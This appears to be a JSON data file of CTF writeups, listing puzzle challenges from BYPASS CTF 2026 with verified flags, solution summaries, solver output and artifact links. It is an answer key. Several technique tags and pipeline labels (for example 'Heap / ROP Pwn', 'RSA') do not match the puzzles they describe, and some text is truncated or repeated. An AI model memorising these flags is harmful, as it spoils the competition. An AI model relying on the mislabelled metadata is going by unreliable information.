wire was never only what the eye can see.\n\n**Recon & Observations:** Analyzed provided Miscellaneous artifacts.\n\n## Step-by-Step Approach / Exploit / Math\n#### Challenge Overview The challenge provides a ZIP archive containing five vertical PNG image strips of birds perched on two power lines. Reconstructing the full image by ordering the strips according to the English sentence formed by their filenames (`i am a good boy`) and inspecting the interleaved RGB least-significant-bit (LSB) plane reveals the hidden null-terminated ASCII flag embedded across the boundary between the first two strips.\n\n1. 1. Butter+Flyyy: - Points: 150 - Author: Jack Sparrow - Flag Format: `BYPASS_CTF{...}`\n2. Challenge Description: > The cities went quiet long ago, but the birds never left. > > Some say that wire once carried five voices, and each voice owned a single word. None of them ever spoke a\n3. Solution: #### Challenge Overview The challenge provides a ZIP archive containing five vertical PNG image strips of birds perched on two power lines. Reconstructing the full image\n4. Stitch left-to-right into a single 1344x756 image: stitched = Image.new('RGB', (sum(im.width for im in imgs), imgs[0].height)) x = 0 for im in imgs: stitched.paste(im, (x, 0)) x += im.width...\n5. Extract interleaved RGB LSB stream (row-major, MSB-first bit packing): im = np.array(stitched) bits = (im & 1).flatten() data = np.packbits(bits, bitorder='big').tobytes() off =...\n\n## Key Commands / Script\n```python\ni.png: size=282991, chunks=[('IHDR', 13), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 20742), ('IEND', 0)], trailing=0\n   am.png: size=238292, chunks=[('IHDR', 13), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 41591), ('IEND', 0)], trailing=0\n   a.png: size=268101, chunks=[('IHDR', 13), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 5852), ('IEND', 0)], trailing=0\n   good.png: size=231669, chunks=[('IHDR', 13), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 34968), ('IEND', 0)], trailing=0\n   boy.png: size=300766, chunks=[('IHDR', 13), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 38517), ('IEND', 0)], trailing=0\n   Saved stitched.png: (1344, 756)\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{YOu_GOt_FlaG}\n```\n\n## Takeaway\n2. Official Challenge Category for `Butter+Flyyy`: The original prompt included the title, point value (`150`), author (`Jack Sparrow`), and description, but not the official scoreboard category label (documented here as `Forensics / Steganography`). 5.\n",
    "artifactUrl": "https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Miscellaneous/butter%2Bfly",
    "artifactLabel": "artifacts/Miscellaneous/butter+fly/",
    "artifactFiles": [
      "butterflyy.zip",
      "inspection-output.txt",
      "solve.py",
      "solver-output.txt",
      "stitched.png"
    ]
  },
  {
    "id": "miscellaneous-cordyceps-census",
    "slug": "cordyceps-census",
    "title": "Cordyceps Census",
    "category": "Miscellaneous",
    "points": 200,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{cordyceps_census_d2cb6be32e9057854b43abc5ade69799}",
    "techniques": [
      "GF(2) / Linear Algebra",
      "DSP / Audio"
    ],
    "summary": "Approach-First Cryptographic & Algorithmic Pipeline Analysis: CSV Integrity Triage, Sudoku-Indexed Dispatch Recovery & 55-Stage Chained SHAKE256 Archive",
    "objective": "Cordyceps Census packages a 55-stage chained cryptographic archive inside a single structured CSV file (Cordyceps_Census.csv). Rather than guessing encodings or inspecting Base64 blobs blindly, an approach-first workflow begins with byte-level CSV triage to verify file hygiene, parse the embedded control contract, and reconstruct the deterministic dependency chain from the initial Sudoku anchor through Stage 55.",
    "triage": "Byte-level inspection of Cordyceps_Census.csv confirms a clean 1,779,901-byte UTF-8 file without BOM, with pure LF line endings (253 LF characters, trailing LF present), zero CRLF sequences, zero null/empty columns, and zero non-ASCII or zero-width Unicode characters. The 253 total rows consist of the 3-column header (type, index, value) followed by 252 data rows partitioned into four record types:",
    "approach": "Cordyceps Census packages a 55-stage chained cryptographic archive inside a single structured CSV file (Cordyceps_Census.csv). Rather than guessing encodings or inspecting Base64 blobs blindly, an approach-first workflow begins with byte-level CSV triage to verify file hygiene, parse the embedded control contract, and reconstruct the deterministic dependency chain from the initial Sudoku anchor through Stage 55.",
    "keySteps": [
      "Approach-First Methodology & Threat Model: Cordyceps Census packages a 55-stage chained cryptographic archive inside a single structured CSV file (Cordyceps_Census.csv).",
      "Source File Triage & Dataset Structure: Byte-level inspection of Cordyceps_Census.csv confirms a clean 1,779,901-byte UTF-8 file without BOM, with pure LF line endings (253 LF characters, trailing...",
      "Step-by-Step Technical Walkthrough: 4.1 Initial Dispatch: 9×9 Sudoku & 57 Glyph Selectors",
      "Visual Evidence & Reconstructed Pipeline: Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): CSV Triage, Sudoku Dispatch & 55-Stage SHAKE256 Chain."
    ],
    "codeSnippet": "",
    "takeaway": "Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): CSV Triage, Sudoku Dispatch & 55-Stage SHAKE256 Chain. Figure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Miscellaneous inputs"
      },
      {
        "label": "GF(2) / Linear Algebra",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "DSP / Audio",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Cordyceps Census"
      }
    ],
    "markdown": "# Cordyceps Census\n\n- **Team:** NotSoSad\n- **Category:** Miscellaneous\n- **Points:** 200\n- **Difficulty:** Hard\n- **Techniques:** GF(2) / Linear Algebra, DSP / Audio\n\n## Challenge Description\n> Approach-First Cryptographic & Algorithmic Pipeline Analysis: CSV Integrity Triage, Sudoku-Indexed Dispatch Recovery & 55-Stage Chained SHAKE256 Archive\n\n## Artifact / Resource Link\n- **Repository Folder:** [artifacts/Miscellaneous/cordyceps-census/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Miscellaneous/cordyceps-census)\n- **Key Artifacts:** `Cordyceps_Census.csv`, `_recon_folios.py`, `_recon_run.py`, `cache.json`, `solve_census.py`\n\n## Challenge Overview & Key Insight\nCordyceps Census packages a 55-stage chained cryptographic archive inside a single structured CSV file (Cordyceps_Census.csv). Rather than guessing encodings or inspecting Base64 blobs blindly, an approach-first workflow begins with byte-level CSV triage to verify file hygiene, parse the embedded control contract, and reconstruct the deterministic dependency chain from the initial Sudoku anchor through Stage 55.\n\n**Recon & Observations:** Byte-level inspection of Cordyceps_Census.csv confirms a clean 1,779,901-byte UTF-8 file without BOM, with pure LF line endings (253 LF characters, trailing LF present), zero CRLF sequences, zero null/empty columns, and zero non-ASCII or zero-width Unicode characters. The 253 total rows consist of the 3-column header (type, index, value) followed by 252 data rows partitioned into four record types:\n\n## Step-by-Step Approach / Exploit / Math\nCordyceps Census packages a 55-stage chained cryptographic archive inside a single structured CSV file (Cordyceps_Census.csv). Rather than guessing encodings or inspecting Base64 blobs blindly, an approach-first workflow begins with byte-level CSV triage to verify file hygiene, parse the embedded control contract, and reconstruct the deterministic dependency chain from the initial Sudoku anchor through Stage 55.\n\n1. Approach-First Methodology & Threat Model: Cordyceps Census packages a 55-stage chained cryptographic archive inside a single structured CSV file (Cordyceps_Census.csv).\n2. Source File Triage & Dataset Structure: Byte-level inspection of Cordyceps_Census.csv confirms a clean 1,779,901-byte UTF-8 file without BOM, with pure LF line endings (253 LF characters, trailing...\n3. Step-by-Step Technical Walkthrough: 4.1 Initial Dispatch: 9×9 Sudoku & 57 Glyph Selectors\n4. Visual Evidence & Reconstructed Pipeline: Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): CSV Triage, Sudoku Dispatch & 55-Stage SHAKE256 Chain.\n\n## Verified Flag\n```text\nBYPASS_CTF{cordyceps_census_d2cb6be32e9057854b43abc5ade69799}\n```\n\n## Takeaway\nFigure 6.1 — Reconstructed Pipeline (Not a Live Capture): CSV Triage, Sudoku Dispatch & 55-Stage SHAKE256 Chain. Figure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.\n",
    "artifactUrl": "https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Miscellaneous/cordyceps-census",
    "artifactLabel": "artifacts/Miscellaneous/cordyceps-census/",
    "artifactFiles": [
      "Cordyceps_Census.csv",
      "_recon_folios.py",
      "_recon_run.py",
      "cache.json",
      "solve_census.py"
    ]
  },
  {
    "id": "miscellaneous-firefly-infected-trials",
    "slug": "firefly-infected-trials",
    "title": "Firefly Infected Trials",
    "category": "Miscellaneous",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{7h3_1mp05518l3_m4ch1n3_dr34m3d}",
    "techniques": [
      "Lattice / LLL",
      "GF(2) / Linear Algebra",
      "RANSAC",
      "ELF / Binary RE"
    ],
    "summary": "- Challenge: Firefly Infected Trials - Category: Unavailable in source (inferred: Digital Logic Reconstruction / Cryptography / Constraint Satisfaction) - Points: 150 - Objective:",
    "objective": "- Challenge: Firefly Infected Trials - Category: Unavailable in source (inferred: Digital Logic Reconstruction / Cryptography / Constraint Satisfaction) - Points: 150 - Objective: Solve `L01` and sequentially decrypt/solve `L02`–`L34` to recover the archive token, decrypt the `sealed_archive` (`Firefly Infected Trials.json`), then recover a GF(2) dispatch and solve 19 multi-case batches (`R01`–`R19`) to decrypt...",
    "triage": "Analyzed provided Miscellaneous artifacts.",
    "approach": "#### Challenge Overview The artifact contains two chained stages: 1. Set 1 (`L01`–`L34`): 34 records chained via `SHA3-256(SHA256(canon_json) u32be(ctr))`. `L34` decrypts to the 64-hex ASCII archive token. 2. Sealed Archive: `HMAC-SHA256(SHA256(token), nonce || u32be(ctr))` + `zlib` yielding `archive_decrypted.json` (245,156 bytes, `sha256: 36d5b0457e6809333fbfdfa32872a657e3f67f8c1e3156fd4bb3adc5d26d18df`). 3.",
    "keySteps": [
      "Challenge Description: - Challenge: Firefly Infected Trials - Category: Unavailable in source (inferred: Digital Logic Reconstruction / Cryptography / Constraint Satisfaction) - Points: 150 - O",
      "Solution: #### Challenge Overview The artifact contains two chained stages: 1. Set 1 (`L01`–`L34`): 34 records chained via `SHA3-256(SHA256(canon_json) u32be(ctr))`. `L34` decrypt"
    ],
    "codeSnippet": "Original Firefly_Infected_Trials.json untouched: sha256=9e28aead594649b53c15b2068a3a499be12a65c5a0d64f4f00cda2de629e3ffa\nSet 1 verified: L02..L34 all 33 SHA-256 digests OK\nSealed archive verified: 245156 bytes, sha256=36d5b0457e6809333fbfdfa32872a657e3f67f8c1e3156fd4bb3adc5d26d18df\nSet 2 dispatch verified: DISPATCH-5046693F11014701A87C8C3F8CB592D3EEE7A8B38E13A2AA (CRC32=1603412823)\nSet 2 verified: R01..R20 all 20 SHAKE256+zlib records OK\nFINAL FLAG: BYPASS_CTF{7h3_1mp05518l3_m4ch1n3_dr34m3d}",
    "takeaway": "#### Challenge Overview The artifact contains two chained stages: 1. Set 1 (`L01`–`L34`): 34 records chained via `SHA3-256(SHA256(canon_json) u32be(ctr))`. `L34` decrypts to the 64-hex ASCII archive token. 2.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Miscellaneous inputs"
      },
      {
        "label": "Lattice / LLL",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "GF(2) / Linear Algebra",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Firefly Infected Trials"
      }
    ],
    "markdown": "# Firefly Infected Trials\n\n- **Team:** NotSoSad\n- **Category:** Miscellaneous\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** Lattice / LLL, GF(2) / Linear Algebra, RANSAC, ELF / Binary RE\n\n## Challenge Description\n> - Challenge: Firefly Infected Trials - Category: Unavailable in source (inferred: Digital Logic Reconstruction / Cryptography / Constraint Satisfaction) - Points: 150 - Objective:\n\n## Artifact / Resource Link\n- **Repository Folder:** [artifacts/Miscellaneous/firefly infected trials/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Miscellaneous/firefly%20infected%20trials)\n- **Key Artifacts:** `Firefly_Infected_Trials.json`, `archive-output.txt`, `inspect_trials.py`, `solver-output.txt`\n\n## Challenge Overview & Key Insight\n- Challenge: Firefly Infected Trials - Category: Unavailable in source (inferred: Digital Logic Reconstruction / Cryptography / Constraint Satisfaction) - Points: 150 - Objective: Solve `L01` and sequentially decrypt/solve `L02`–`L34` to recover the archive token, decrypt the `sealed_archive` (`Firefly Infected Trials.json`), then recover a GF(2) dispatch and solve 19 multi-case batches (`R01`–`R19`) to decrypt...\n\n**Recon & Observations:** Analyzed provided Miscellaneous artifacts.\n\n## Step-by-Step Approach / Exploit / Math\n#### Challenge Overview The artifact contains two chained stages: 1. Set 1 (`L01`–`L34`): 34 records chained via `SHA3-256(SHA256(canon_json) u32be(ctr))`. `L34` decrypts to the 64-hex ASCII archive token. 2. Sealed Archive: `HMAC-SHA256(SHA256(token), nonce || u32be(ctr))` + `zlib` yielding `archive_decrypted.json` (245,156 bytes, `sha256: 36d5b0457e6809333fbfdfa32872a657e3f67f8c1e3156fd4bb3adc5d26d18df`). 3.\n\n1. Challenge Description: - Challenge: Firefly Infected Trials - Category: Unavailable in source (inferred: Digital Logic Reconstruction / Cryptography / Constraint Satisfaction) - Points: 150 - O\n2. Solution: #### Challenge Overview The artifact contains two chained stages: 1. Set 1 (`L01`–`L34`): 34 records chained via `SHA3-256(SHA256(canon_json) u32be(ctr))`. `L34` decrypt\n\n## Key Commands / Script\n```python\nOriginal Firefly_Infected_Trials.json untouched: sha256=9e28aead594649b53c15b2068a3a499be12a65c5a0d64f4f00cda2de629e3ffa\nSet 1 verified: L02..L34 all 33 SHA-256 digests OK\nSealed archive verified: 245156 bytes, sha256=36d5b0457e6809333fbfdfa32872a657e3f67f8c1e3156fd4bb3adc5d26d18df\nSet 2 dispatch verified: DISPATCH-5046693F11014701A87C8C3F8CB592D3EEE7A8B38E13A2AA (CRC32=1603412823)\nSet 2 verified: R01..R20 all 20 SHAKE256+zlib records OK\nFINAL FLAG: BYPASS_CTF{7h3_1mp05518l3_m4ch1n3_dr34m3d}\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{7h3_1mp05518l3_m4ch1n3_dr34m3d}\n```\n\n## Takeaway\n#### Challenge Overview The artifact contains two chained stages: 1. Set 1 (`L01`–`L34`): 34 records chained via `SHA3-256(SHA256(canon_json) u32be(ctr))`. `L34` decrypts to the 64-hex ASCII archive token. 2.\n",
    "artifactUrl": "https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Miscellaneous/firefly%20infected%20trials",
    "artifactLabel": "artifacts/Miscellaneous/firefly infected trials/",
    "artifactFiles": [
      "Firefly_Infected_Trials.json",
      "archive-output.txt",
      "inspect_trials.py",
      "solver-output.txt"
    ]
  },
  {
    "id": "miscellaneous-residual-signal",
    "slug": "residual-signal",
    "title": "Residual Signal",
    "category": "Miscellaneous",
    "points": 250,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{DUSK_F4LLS_TW1CE}",
    "techniques": [
      "RSA",
      "DSP / Audio",
      "LSB / Stego",
      "Heap / ROP Pwn"
    ],
    "summary": "Approach-First Web/Stego/DSP Forensics: Custom Scrollbar Asset Triage, Boustrophedon 2-LSB Extraction, 16-Track Tape Reassembly & 256-Point Hann STFT",
    "objective": "Residual Signal begins on the event homepage, where dozens of theme assets (/event-2612/forest.png, bypass-menu.mp3, scene*.webp, and interactive endpoints like /confirm?low=init) act as atmospheric decoys. An approach-first triage isolates anomalous custom UI code: event-2612_rail.js and art_rail.css bind a custom #rail scrollbar whose ::before and ::after pseudo-elements render /art/streak.png—an unusually tall...",
    "triage": "Custom #rail Scrollbar: event-2612_rail.js updates --fill on #rail based on scrollY, while art_rail.css paints url(/art/streak.png) across a narrow 18 px strip—hiding a 32×8192 RGBA matrix in plain sight. Decoy Elimination: Static site bundles (/event-2612/*) and /confirm?low=init return standard UI/CTFd payloads without embedded steganographic headers or custom LSB channels, so analysis focuses exclusively on...",
    "approach": "Residual Signal begins on the event homepage, where dozens of theme assets (/event-2612/forest.png, bypass-menu.mp3, scene*.webp, and interactive endpoints like /confirm?low=init) act as atmospheric decoys. An approach-first triage isolates anomalous custom UI code: event-2612_rail.js and art_rail.css bind a custom #rail scrollbar whose ::before and ::after pseudo-elements render /art/streak.png—an unusually tall 32×8192 RGBA image (262,144 pixels) that carries the entire multi-stage payload.",
    "keySteps": [
      "Approach-First Methodology & Decoy Elimination: Residual Signal begins on the event homepage, where dozens of theme assets (/event-2612/forest.png, bypass-menu.mp3, scene*.webp, and interactive...",
      "Web Triage & Decoy Elimination: Custom #rail Scrollbar: event-2612_rail.js updates --fill on #rail based on scrollY, while art_rail.css paints url(/art/streak.png) across a narrow 18 px...",
      "Step-by-Step Technical Walkthrough: 4.1 Stage 1 — PNG tEXt Description & Rows y=0..127 Blue 2-LSB Ledger",
      "Visual Evidence & Multi-Stage Decode Diagram: Figure 6.1 — Reconstructed Multi-Stage Decode Diagram (Not a Live Capture)."
    ],
    "codeSnippet": "",
    "takeaway": "Figure 6.1 — Reconstructed Multi-Stage Decode Diagram (Not a Live Capture). Figure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Miscellaneous inputs"
      },
      {
        "label": "RSA",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "DSP / Audio",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Residual Signal"
      }
    ],
    "markdown": "# Residual Signal\n\n- **Team:** NotSoSad\n- **Category:** Miscellaneous\n- **Points:** 250\n- **Difficulty:** Hard\n- **Techniques:** RSA, DSP / Audio, LSB / Stego, Heap / ROP Pwn\n\n## Challenge Description\n> Approach-First Web/Stego/DSP Forensics: Custom Scrollbar Asset Triage, Boustrophedon 2-LSB Extraction, 16-Track Tape Reassembly & 256-Point Hann STFT\n\n## Artifact / Resource Link\n- **Status:** `Remote / Reference Only (No local binary)`\n\n## Challenge Overview & Key Insight\nResidual Signal begins on the event homepage, where dozens of theme assets (/event-2612/forest.png, bypass-menu.mp3, scene*.webp, and interactive endpoints like /confirm?low=init) act as atmospheric decoys. An approach-first triage isolates anomalous custom UI code: event-2612_rail.js and art_rail.css bind a custom #rail scrollbar whose ::before and ::after pseudo-elements render /art/streak.png—an unusually tall...\n\n**Recon & Observations:** Custom #rail Scrollbar: event-2612_rail.js updates --fill on #rail based on scrollY, while art_rail.css paints url(/art/streak.png) across a narrow 18 px strip—hiding a 32×8192 RGBA matrix in plain sight. Decoy Elimination: Static site bundles (/event-2612/*) and /confirm?low=init return standard UI/CTFd payloads without embedded steganographic headers or custom LSB channels, so analysis focuses exclusively on...\n\n## Step-by-Step Approach / Exploit / Math\nResidual Signal begins on the event homepage, where dozens of theme assets (/event-2612/forest.png, bypass-menu.mp3, scene*.webp, and interactive endpoints like /confirm?low=init) act as atmospheric decoys. An approach-first triage isolates anomalous custom UI code: event-2612_rail.js and art_rail.css bind a custom #rail scrollbar whose ::before and ::after pseudo-elements render /art/streak.png—an unusually tall 32×8192 RGBA image (262,144 pixels) that carries the entire multi-stage payload.\n\n1. Approach-First Methodology & Decoy Elimination: Residual Signal begins on the event homepage, where dozens of theme assets (/event-2612/forest.png, bypass-menu.mp3, scene*.webp, and interactive...\n2. Web Triage & Decoy Elimination: Custom #rail Scrollbar: event-2612_rail.js updates --fill on #rail based on scrollY, while art_rail.css paints url(/art/streak.png) across a narrow 18 px...\n3. Step-by-Step Technical Walkthrough: 4.1 Stage 1 — PNG tEXt Description & Rows y=0..127 Blue 2-LSB Ledger\n4. Visual Evidence & Multi-Stage Decode Diagram: Figure 6.1 — Reconstructed Multi-Stage Decode Diagram (Not a Live Capture).\n\n## Verified Flag\n```text\nBYPASS_CTF{DUSK_F4LLS_TW1CE}\n```\n\n## Takeaway\nFigure 6.1 — Reconstructed Multi-Stage Decode Diagram (Not a Live Capture). Figure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.\n"
  },
  {
    "id": "miscellaneous-seraphite-headcount",
    "slug": "seraphite-headcount",
    "title": "Seraphite Headcount",
    "category": "Miscellaneous",
    "points": 200,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{n0_0n3_15_ju57_4_num83r}",
    "techniques": [
      "Miscellaneous"
    ],
    "summary": "Recover the hidden dispatch and verify the final flag for Seraphite Headcount.",
    "objective": "Recover the hidden dispatch and verify the final flag for Seraphite Headcount.",
    "triage": "Inspected challenge artifacts in Miscellaneous (seraphite headcount), identifying multi-layer structured records and verification hashes.",
    "approach": "=== CENSUS 0: BUNKROOM TABLE === Unique solutions: 1 2 4 1 5 3 3 5 2 1 4 1 3 5 4 2 4 1 3 2 5 5 2 4 3 1 === CENSUS 1: PROCESSION LINE === Unique solutions: 1 Order: [5, 1, 2, 3, 4, 0, 6, 7] === CENSUS 2: WITNESS GROUPS === Unique solutions: 1 Assignment: [1, 0, 1, 0, 1, 1, 0, 1, 0, 1, 0, 1, 0] === NATIVE TOKEN === All census constraints: VERIFIED SHA256: 09515f1c3c5aa28218aafb219a984771dfd48db47",
    "keySteps": [
      "Parse structured challenge artifacts and integrity manifests.",
      "Solve each stage constraint / cryptographic layer deterministically.",
      "Verify SHA-256 checksums and extract final flag."
    ],
    "codeSnippet": "",
    "takeaway": "Automated stage-by-stage verification and hash checking ensured exact recovery of Seraphite Headcount.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Miscellaneous inputs"
      },
      {
        "label": "Miscellaneous",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "Analysis",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Seraphite Headcount"
      }
    ],
    "markdown": "# Seraphite Headcount\n\n- **Team:** NotSoSad\n- **Category:** Miscellaneous\n- **Points:** 200\n- **Difficulty:** Hard\n- **Techniques:** Miscellaneous\n\n## Challenge Description\n> Recover the hidden dispatch and verify the final flag for Seraphite Headcount.\n\n## Artifact / Resource Link\n- **Repository Folder:** [artifacts/Miscellaneous/seraphite headcount/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Miscellaneous/seraphite%20headcount)\n- **Key Artifacts:** `census-output.txt`\n\n## Challenge Overview & Key Insight\nRecover the hidden dispatch and verify the final flag for Seraphite Headcount.\n\n**Recon & Observations:** Inspected challenge artifacts in Miscellaneous (seraphite headcount), identifying multi-layer structured records and verification hashes.\n\n## Step-by-Step Approach / Exploit / Math\n=== CENSUS 0: BUNKROOM TABLE === Unique solutions: 1 2 4 1 5 3 3 5 2 1 4 1 3 5 4 2 4 1 3 2 5 5 2 4 3 1 === CENSUS 1: PROCESSION LINE === Unique solutions: 1 Order: [5, 1, 2, 3, 4, 0, 6, 7] === CENSUS 2: WITNESS GROUPS === Unique solutions: 1 Assignment: [1, 0, 1, 0, 1, 1, 0, 1, 0, 1, 0, 1, 0] === NATIVE TOKEN === All census constraints: VERIFIED SHA256: 09515f1c3c5aa28218aafb219a984771dfd48db47\n\n1. Parse structured challenge artifacts and integrity manifests.\n2. Solve each stage constraint / cryptographic layer deterministically.\n3. Verify SHA-256 checksums and extract final flag.\n\n## Verified Flag\n```text\nBYPASS_CTF{n0_0n3_15_ju57_4_num83r}\n```\n\n## Takeaway\nAutomated stage-by-stage verification and hash checking ensured exact recovery of Seraphite Headcount.\n",
    "artifactUrl": "https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Miscellaneous/seraphite%20headcount",
    "artifactLabel": "artifacts/Miscellaneous/seraphite headcount/",
    "artifactFiles": [
      "census-output.txt"
    ]
  },
  {
    "id": "miscellaneous-silver-lake-supply-run",
    "slug": "silver-lake-supply-run",
    "title": "Silver Lake Supply Run",
    "category": "Miscellaneous",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{0n3_m0r3_m1l3_83f0r3_d4wn}",
    "techniques": [
      "Lattice / LLL",
      "RSA",
      "RANSAC",
      "Heap / ROP Pwn"
    ],
    "summary": "Points: 150 Author: `jasuskixd` Flag Format: `BYPASS_CTF{...}` > A supply convoy attempting to reach Silver Lake vanished during a brutal winter storm. Its surviving route register",
    "objective": "Points: 150 Author: `jasuskixd` Flag Format: `BYPASS_CTF{...}` > A supply convoy attempting to reach Silver Lake vanished during a brutal winter storm. Its surviving route register documents hazardous crossings, limited supplies, delayed departures and a series of difficult logistical decisions. The travelers updated their plans as conditions changed, leaving behind a record of their reasoning.",
    "triage": "Analyzed provided Miscellaneous artifacts.",
    "approach": "#### Challenge Overview Silver Lake Supply Run is a two-stage, hash-chained algorithmic and cryptographic puzzle relay. Each unlocked record must be solved accurately so its canonical answer derives the stream-cipher key that decrypts the next stage: 1. Stage 1 (`W01`–`W43` → `W44`): 43 chained JSON algorithmic records decrypting via a `BLAKE2s` counter-mode stream cipher keyed by `SHA-256(compact_canonical_json(previous_result))`, culminating in an ASCII archive token (`W44`). 2.",
    "keySteps": [
      "BYPASS CTF 2026 — Recovered Technical Writeup (Silver Lake Supply Run): > Scope note: This document covers the single challenge solved in conversation `b3a459b9-827e-4dd5-b86b-a37b7a28683c` (Silver...",
      "Challenge Description: Points: 150 Author: `jasuskixd` Flag Format: `BYPASS_CTF{...}` > A supply convoy attempting to reach Silver Lake vanished during a brutal winter storm. Its surviving rout",
      "Solution: #### Challenge Overview Silver Lake Supply Run is a two-stage, hash-chained algorithmic and cryptographic puzzle relay. Each unlocked record must be solved accurately so",
      "C. Missing Information: - Official challenge category: Not included in the original challenge prompt text. (Categorized descriptively as Misc / Algorithmic / Cryptography based on challenge cont",
      "D. Export: This writeup has been exported to: `/mnt/data/GY/Study/MISC/Hackathon/Bypass CTF/BYPASS_CTF_2026_Recovered_Writeups_Silver_Lake_Supply_Run.md`"
    ],
    "codeSnippet": "import base64\nimport hashlib\nimport hmac\nimport sys\nimport zlib\n\nTOKEN = b\"b89fee0bfd51fe1eb0df73eb2ec37871a3fdee450f746a3f677619a3ba21885a\"\nNONCE = bytes.fromhex(\"1c0bb37de49280c0df156f9f029c3742\")\nEXPECTED_SHA256 = \"5c6344480ba85359536eec9c0f88eee089daf58d3b20b3dee116b6825d733d56\"\n\ndef decrypt_archive(b64_data: str) -> bytes:\n    ct = base64.b64decode(\"\".join(b64_data.split()))\n    key = hashlib.sha256(TOKEN).digest()\n    stream = bytearray()\n    ctr = 0\n    while len(stream) < len(ct):\n        stream.extend(hmac.new(key, NONCE + ctr.to_bytes(4, \"big\"), hashlib.sha256).digest())\n        ctr += 1\n    xored = bytes(a ^ b for a, b in zip(ct, stream[:len(ct)]))\n    pt = zlib.decompress(xored)\n    actual = hashlib.sha256(pt).hexdigest()\n    print(f\"len={len(pt)}, sha256={actual}, match={actual == EXPECTED_SHA256}\")\n    return pt\n\nif __name__ == \"__main__\":\n    b64_path = sys.argv[1] if len(sys.argv) > 1 else \"sealed.b64\"\n    pt = decrypt_archive(open(b64_path).read())\n    out = \"Silver Lake Supply Run.txt\"\n    open(out, \"wb\").write(pt)\n    print(f\"Wrote {out}\")",
    "takeaway": "This writeup has been exported to: `/mnt/data/GY/Study/MISC/Hackathon/Bypass CTF/BYPASS_CTF_2026_Recovered_Writeups_Silver_Lake_Supply_Run.md`",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Miscellaneous inputs"
      },
      {
        "label": "Lattice / LLL",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "RSA",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Silver Lake Supply Run"
      }
    ],
    "markdown": "# Silver Lake Supply Run\n\n- **Team:** NotSoSad\n- **Category:** Miscellaneous\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** Lattice / LLL, RSA, RANSAC, Heap / ROP Pwn\n\n## Challenge Description\n> Points: 150 Author: `jasuskixd` Flag Format: `BYPASS_CTF{...}` > A supply convoy attempting to reach Silver Lake vanished during a brutal winter storm. Its surviving route register\n\n## Artifact / Resource Link\n- **Repository Folder:** [artifacts/Miscellaneous/silver lake supply run/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Miscellaneous/silver%20lake%20supply%20run)\n- **Key Artifacts:** `Silver_Lake_Supply_Run.txt`, `archive-output.txt`, `outer-output.txt`, `solve.py`, `solver-output.txt`\n\n## Challenge Overview & Key Insight\nPoints: 150 Author: `jasuskixd` Flag Format: `BYPASS_CTF{...}` > A supply convoy attempting to reach Silver Lake vanished during a brutal winter storm. Its surviving route register documents hazardous crossings, limited supplies, delayed departures and a series of difficult logistical decisions. The travelers updated their plans as conditions changed, leaving behind a record of their reasoning.\n\n**Recon & Observations:** Analyzed provided Miscellaneous artifacts.\n\n## Step-by-Step Approach / Exploit / Math\n#### Challenge Overview Silver Lake Supply Run is a two-stage, hash-chained algorithmic and cryptographic puzzle relay. Each unlocked record must be solved accurately so its canonical answer derives the stream-cipher key that decrypts the next stage: 1. Stage 1 (`W01`–`W43` → `W44`): 43 chained JSON algorithmic records decrypting via a `BLAKE2s` counter-mode stream cipher keyed by `SHA-256(compact_canonical_json(previous_result))`, culminating in an ASCII archive token (`W44`). 2.\n\n1. BYPASS CTF 2026 — Recovered Technical Writeup (Silver Lake Supply Run): > Scope note: This document covers the single challenge solved in conversation `b3a459b9-827e-4dd5-b86b-a37b7a28683c` (Silver...\n2. Challenge Description: Points: 150 Author: `jasuskixd` Flag Format: `BYPASS_CTF{...}` > A supply convoy attempting to reach Silver Lake vanished during a brutal winter storm. Its surviving rout\n3. Solution: #### Challenge Overview Silver Lake Supply Run is a two-stage, hash-chained algorithmic and cryptographic puzzle relay. Each unlocked record must be solved accurately 